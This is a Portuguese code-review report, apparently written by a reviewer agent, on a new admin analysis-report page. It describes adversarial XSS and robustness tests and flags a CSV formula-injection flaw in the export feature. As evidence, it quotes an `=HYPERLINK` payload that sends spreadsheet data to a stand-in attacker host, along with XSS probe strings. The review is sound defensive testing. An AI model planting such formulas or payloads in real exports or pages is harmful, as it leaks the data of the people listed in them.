# Revisão — relatorio-analises (rodada 1)

**Veredito:** REPROVADO (correções necessárias). Só uma correção é necessária (item 1, importante). O resto está aprovado.

**Escopo respeitado?** Sim. Arquivos do diff desta tarefa: `src/pages/admin/RelatorioAnalises.tsx` (novo), `AdminShell.tsx` (+3), `AdminSidebar.tsx` (+5) e `admin.css` (+340, só no fim). Isso confere com o `02-implementacao.md`. `relatorioUi.tsx`, `adminUi.tsx` e `PageHeader.tsx` não foram alterados. Não há dependências novas. As outras alterações locais (`src/App.tsx`, `public/inscricao/*`, `src/assets/banner-certificacoes.webp`) ficaram fora da revisão, como pedido.

**Testes rodados pelo reviewer:**
- `npx tsc --noEmit -p .`: 3 erros, todos antigos e de outros arquivos (`src/App.tsx:1777`, `src/App.tsx:1787` e `src/components/screens/ProfileScreen.tsx:242`). Nenhum erro nos arquivos tocados. O `npm run lint` do projeto é o mesmo `tsc`.
- Teste adversarial próprio com Playwright contra o dev server em `:3001` e um servidor falso na porta 4791 (`scratchpad/review-an/mock-adv.cjs` e `test-adv.cjs`). Resultado: **14/15 OK**. A única falha é o item 1.
  - **XSS:** payloads `<img onerror>` e `<script>` em `titulo`, `resumo`, `erro`, `rotulo`, `erro` da faixa e `tipo` de evento, e HTML em `{erro}` de um HTTP 500. Tudo aparece como texto. Não há `<img>`/`<script>` no DOM nem execução (`window.__XSS` fica indefinido), e o modal de detalhes abre sem erro para todas as 6 linhas. O código não usa `dangerouslySetInnerHTML`.
  - **Robustez:** item `null`, item string, `id` numérico, `titulo` objeto, `candidato` array, `status` nulo ou em minúsculas, `faixas: [null, 1, 'x', {...}]`, `eventos: 'x'`, `_count: null` e data inválida. Tudo renderiza sem erro de console. Uma resposta em objeto (`{analises: []}`) mostra "resposta inesperada".
  - **Link "Abrir":** o `href` é sempre `https://119.8.150.97.sslip.io/proof-analyzer/#/analise/<id codificado>`. Um id `javascript:alert(1)` vira `#/analise/javascript%3Aalert(1)`. O `rel="noopener noreferrer"` e o `target="_blank"` estão presentes na tabela (L761) e no modal (L466).
  - **Corrida:** (a) sair da tela durante uma carga lenta (6 s), trocar a base e voltar: a resposta lenta antiga não sobrescreve a nova e a tela não fica presa em "carregando". (b) "Atualizar" lento, sair e voltar: mesmo resultado. Nenhum erro de console.
  - **Só GET:** o log do servidor falso registrou apenas `GET .../analises`, sem `OPTIONS` (não há preflight) e sem nenhum POST/DELETE. Cada carga aparece duplicada no dev porque o `admin.tsx` usa `React.StrictMode`, e a primeira requisição é abortada. Isso é esperado e não acontece no build.
  - **Erro HTTP:** a mensagem do servidor é cortada em 200 caracteres (o texto exibido ficou com 312 caracteres no total).
- Revisão do código de carga (`useAnalises`, L365–424): o tempo-limite cobre `fetch` e `res.text()`, e o timer é limpo no `finally`. Uma requisição substituída ou desmontada não chama `setRows`/`setError`/`setLoading` (guarda `reqRef.current !== ctrl`). Os erros de rede e de abort caem na mensagem certa.
- CSS novo: todos os seletores levam uma classe `.adm-an-*` no composto ou ficam escopados em `.adm-an-page`. Os keyframes (`admAnSpin`, `admAnPulse`) têm nomes únicos. O modal não usa portal, então herda os tokens de `.adm-an-page`. Não encontrei vazamento para os outros relatórios.

## Problemas

### 1. Exportação CSV e Copiar permitem injeção de fórmula (CSV injection) com dados de API externa
- **Problema:** as colunas `Candidato`, `Prova`, `Identificador`, `Resumo do modelo` e `Erro` vêm da API pública do analisador, que não tem autenticação. Elas vão para o CSV (e para o "Copiar", em TSV) sem neutralizar valores que começam com `=`, `+`, `-`, `@`, tab ou CR. O `csvField` compartilhado só põe aspas quando há `;`, `"` ou quebra de linha, e as aspas não impedem o Excel de avaliar a fórmula. O XLS está a salvo porque força texto com `mso-number-format:'\@'`.
- **Arquivo:** `src/pages/admin/RelatorioAnalises.tsx:333-334,354,356-357` (as células `cell` mandam o texto cru para a exportação). A causa está em `src/pages/admin/relatorioUi.tsx:77-88` (`toTsv`/`csvField`).
- **Evidência:** CSV baixado pelo botão "Exportar CSV" com o servidor falso adversarial (`scratchpad/review-an/adv-csv.txt`):
  ```
  14/10/2026 07:00:00;"=HYPERLINK(""http://evil.example/?d=""&A1,""clique"")";...
  14/10/2026 06:00:00;@SUM(1+1);+SUM(1,2);—;Falhou;;0;0;0;-2+3;Outra;;"=1+1 <img ...>";...
  ```
  Ao abrir esse arquivo no Excel ou no Sheets, as células são avaliadas como fórmula.
- **Impacto:** qualquer pessoa que consiga criar uma análise na API aberta (por exemplo, com o nome do candidato ou o título) pode fazer o Excel do admin executar uma fórmula. Isso permite vazar dados da planilha (nomes, vereditos e resumos de outros candidatos) por `HYPERLINK`/`WEBSERVICE`, ou disparar avisos de DDE. Este é o primeiro relatório do admin que exporta dados de origem externa e sem autenticação. Os outros usam dados locais do protótipo.
- **Correção necessária:** neutralizar as células de texto que começam com `=`, `+`, `-`, `@`, `\t` ou `\r`, prefixando `'` (padrão OWASP), no CSV e no Copiar. Há duas opções:
  - (a) Corrigir no `csvField`/`toTsv` de `relatorioUi.tsx`. É a opção recomendada, porque protege todos os relatórios, mas sai do escopo do plano e precisa do aval do Orquestrador.
  - (b) Aplicar só nas `cell` de texto do `RelatorioAnalises.tsx`. Fica dentro do escopo, mas o `'` também aparece no XLS, que já trata o conteúdo como texto.

  Nos dois casos, a coluna "Link da análise" (que começa com `https`) e os números não mudam.
- **Severidade:** importante

### 2. "Alta" no modal fica vermelho mesmo quando os alertas altos foram descartados, e destoa do total de "graves"
- **Problema:** pela decisão 2, "graves" conta os alertas `high` que **não** foram descartados (L147), e é esse número que aparece no resumo do modal (L541). Já a tabela por tipo conta todo `high`, inclusive os descartados, e pinta a célula de vermelho sempre que `g.high > 0` (L564).
- **Arquivo:** `src/pages/admin/RelatorioAnalises.tsx:445,564` (comparar com L147 e L541)
- **Evidência:** com um evento `{ tipo: 'tab_change', gravidade: 'high', status: 'discarded' }`, o resumo mostra "0 graves", mas a linha "Troca de aba" mostra "Alta 1" em vermelho (`adm-an-txt-bad`).
- **Impacto:** é só uma inconsistência visual, que pode fazer o auditor achar que ainda há algo grave a revisar. Os dados não estão errados.
- **Correção necessária (opcional):** pintar de vermelho com base nos `high` não descartados, ou mostrar "Alta" e "graves" de forma coerente com a decisão 2.
- **Severidade:** menor

## Aderência ao plano (conferido)
- Fonte de dados, sobrescrita `window.__ANALISE_API_BASE_TESTE`, URL de "Abrir", `AbortController` de 20 s e os estados de carregando, erro com "Tentar novamente", vazio, vazio por filtro e "Atualizar": tudo ok.
- Menu (`rel-analises`, "Análises de provas") registrado em `AdminSidebar` e `AdminShell`: ok. O item ficou no subgrupo "Certificação", conforme a decisão 4 documentada.
- Filtros (busca, período, status, veredito, origem com `cert1-0-`), indicadores, tabela ordenável e paginada, colunas e rótulos pt-BR do plano: ok.
- Modal de detalhes com resumo, erro, faixas, alertas por tipo e gravidade, identificador e link: ok.
- Desvios documentados e aceitáveis: o "Atualizar" ficou na faixa de resumo e não no `ReportToolbar`; a duração mostrada é a maior faixa e não a soma (decisão 1); "graves" exclui os descartados (decisão 2). A decisão de produto fica com o Orquestrador e o usuário.

## Contagem
- Bloqueante: 0
- Importante: 1 (item 1)
- Menor: 1 (item 2)

## Itens da rodada anterior
Não se aplica (rodada 1).
